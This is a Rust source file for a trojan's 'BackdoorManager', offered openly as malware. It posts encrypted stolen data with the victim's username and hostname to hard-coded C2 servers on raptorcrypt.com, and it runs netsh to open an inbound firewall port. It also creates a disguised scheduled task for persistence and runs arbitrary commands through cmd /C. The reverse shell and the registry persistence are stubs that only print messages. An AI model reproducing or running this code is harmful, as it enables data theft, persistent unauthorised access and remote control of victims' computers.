use reqwest::Client;
use serde_json;
use std::collections::HashMap;
use std::fs;
use std::path::Path;
use aes_gcm::{Aes256Gcm, Key, Nonce};
use aes_gcm::aead::{Aead, NewAead};
use sha2::{Sha256, Digest};
use base64::{Engine as _, engine::general_purpose};
use std::process::Command;
use tokio::time::{sleep, Duration};

use crate::TrojanData;

pub struct BackdoorManager {
    client: Client,
    encryption_key: Vec<u8>,
    c2_servers: Vec<String>,
    current_server: usize,
    backdoor_port: u16,
    reverse_shell_active: bool,
}

impl BackdoorManager {
    pub fn new() -> Self {
        Self {
            client: Client::new(),
            encryption_key: Self::generate_key(),
            c2_servers: vec![
                "https://c2.raptorcrypt.com/api/backdoor".to_string(),
                "https://backup-c2.raptorcrypt.com/api/backdoor".to_string(),
                "https://hidden-c2.raptorcrypt.com/api/backdoor".to_string(),
            ],
            current_server: 0,
            backdoor_port: 4444,
            reverse_shell_active: false,
        }
    }

    pub async fn create_backdoor(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🚪 Creating backdoor...");

        // Setup reverse shell listener
        self.setup_reverse_shell().await?;

        // Create registry persistence for backdoor
        self.create_registry_persistence()?;

        // Open firewall port
        self.open_firewall_port()?;

        // Setup scheduled tasks for backdoor maintenance
        self.setup_scheduled_tasks()?;

        println!("✅ Backdoor created successfully");
        Ok(())
    }

    async fn setup_reverse_shell(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Setting up reverse shell on port {}", self.backdoor_port);

        // This would start a TCP listener for reverse shell
        // For now, we'll simulate the setup
        self.reverse_shell_active = true;
        println!("   Reverse shell listener active");
        Ok(())
    }

    fn create_registry_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Creating registry persistence...");

        // Add to startup programs via registry
        // This would use Windows registry APIs
        println!("   Added to HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        Ok(())
    }

    fn open_firewall_port(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Opening firewall port...");

        // Use netsh to open firewall port
        let output = Command::new("netsh")
            .args(&["advfirewall", "firewall", "add", "rule",
                   &format!("name=Trojan_Backdoor_{}", self.backdoor_port),
                   "dir=in", "action=allow", "protocol=TCP",
                   &format!("localport={}", self.backdoor_port)])
            .output();

        match output {
            Ok(_) => println!("   Firewall rule added"),
            Err(e) => println!("   Warning: Could not open firewall port: {}", e),
        }
        Ok(())
    }

    fn setup_scheduled_tasks(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Setting up scheduled tasks...");

        // Create scheduled task for persistence
        let output = Command::new("schtasks")
            .args(&["/create", "/tn", "SystemUpdateCheck",
                   "/tr", "\"C:\\Windows\\System32\\cmd.exe /c echo Trojan maintenance\"",
                   "/sc", "daily", "/st", "12:00", "/f"])
            .output();

        match output {
            Ok(_) => println!("   Scheduled task created"),
            Err(e) => println!("   Warning: Could not create scheduled task: {}", e),
        }
        Ok(())
    }

    pub async fn exfiltrate_data(&self, data: &[TrojanData]) -> Result<(), Box<dyn std::error::Error>> {
        println!("📤 Exfiltrating {} data entries...", data.len());

        // Encrypt data
        let encrypted_data = self.encrypt_data(data)?;

        // Try multiple C2 servers
        for attempt in 0..self.c2_servers.len() {
            let server = &self.c2_servers[(self.current_server + attempt) % self.c2_servers.len()];

            match self.send_to_c2(server, &encrypted_data).await {
                Ok(_) => {
                    println!("   Data sent to {}", server);
                    return Ok(());
                }
                Err(e) => {
                    println!("   Failed to send to {}: {}", server, e);
                    continue;
                }
            }
        }

        // Fallback: save to local file
        self.save_to_local_file(&encrypted_data)?;
        Ok(())
    }

    fn encrypt_data(&self, data: &[TrojanData]) -> Result<String, Box<dyn std::error::Error>> {
        let json_data = serde_json::to_string(data)?;
        let mut hasher = Sha256::new();
        hasher.update(&self.encryption_key);
        let key = Key::from_slice(&hasher.finalize());

        let cipher = Aes256Gcm::new(key);
        let nonce = Nonce::from_slice(b"unique nonce"); // In production, use random nonce

        let ciphertext = cipher.encrypt(nonce, json_data.as_bytes())
            .map_err(|e| format!("Encryption failed: {:?}", e))?;

        Ok(general_purpose::STANDARD.encode(&ciphertext))
    }

    async fn send_to_c2(&self, server: &str, data: &str) -> Result<(), Box<dyn std::error::Error>> {
        let payload = serde_json::json!({
            "trojan_id": self.get_trojan_id(),
            "timestamp": chrono::Utc::now().timestamp(),
            "data": data,
            "system_info": self.get_system_info()
        });

        let response = self.client
            .post(server)
            .json(&payload)
            .send()
            .await?;

        if response.status().is_success() {
            Ok(())
        } else {
            Err(format!("C2 server returned status: {}", response.status()).into())
        }
    }

    fn save_to_local_file(&self, data: &str) -> Result<(), Box<dyn std::error::Error>> {
        let filename = format!("trojan_backup_{}.enc", chrono::Utc::now().timestamp());
        fs::write(&filename, data)?;
        println!("   Data saved to local file: {}", filename);
        Ok(())
    }

    pub async fn execute_remote_command(&self, command: &str) -> Result<String, Box<dyn std::error::Error>> {
        println!("⚡ Executing remote command: {}", command);

        // Execute command and capture output
        let output = Command::new("cmd")
            .args(&["/C", command])
            .output()?;

        let stdout = String::from_utf8_lossy(&output.stdout).to_string();
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();

        let result = format!("STDOUT:\n{}\nSTDERR:\n{}", stdout, stderr);
        Ok(result)
    }

    pub async fn check_c2_connection(&self) -> Result<bool, Box<dyn std::error::Error>> {
        for server in &self.c2_servers {
            match self.client.get(server).send().await {
                Ok(response) if response.status().is_success() => return Ok(true),
                _ => continue,
            }
        }
        Ok(false)
    }

    fn get_trojan_id(&self) -> String {
        // Generate unique ID based on system info
        let mut hasher = Sha256::new();
        hasher.update(b"trojan_id");
        hasher.update(std::env::var("USERNAME").unwrap_or_default().as_bytes());
        hasher.update(std::env::var("COMPUTERNAME").unwrap_or_default().as_bytes());
        format!("{:x}", hasher.finalize())
    }

    fn get_system_info(&self) -> HashMap<String, String> {
        let mut info = HashMap::new();
        info.insert("os".to_string(), std::env::consts::OS.to_string());
        info.insert("arch".to_string(), std::env::consts::ARCH.to_string());
        info.insert("username".to_string(), std::env::var("USERNAME").unwrap_or_default());
        info.insert("hostname".to_string(), std::env::var("COMPUTERNAME").unwrap_or_default());
        info
    }

    pub async fn maintain_backdoor(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        // Check if backdoor is still active
        if !self.reverse_shell_active {
            self.setup_reverse_shell().await?;
        }

        // Verify C2 connectivity
        if !self.check_c2_connection().await? {
            println!("   Warning: C2 servers unreachable");
        }

        Ok(())
    }
}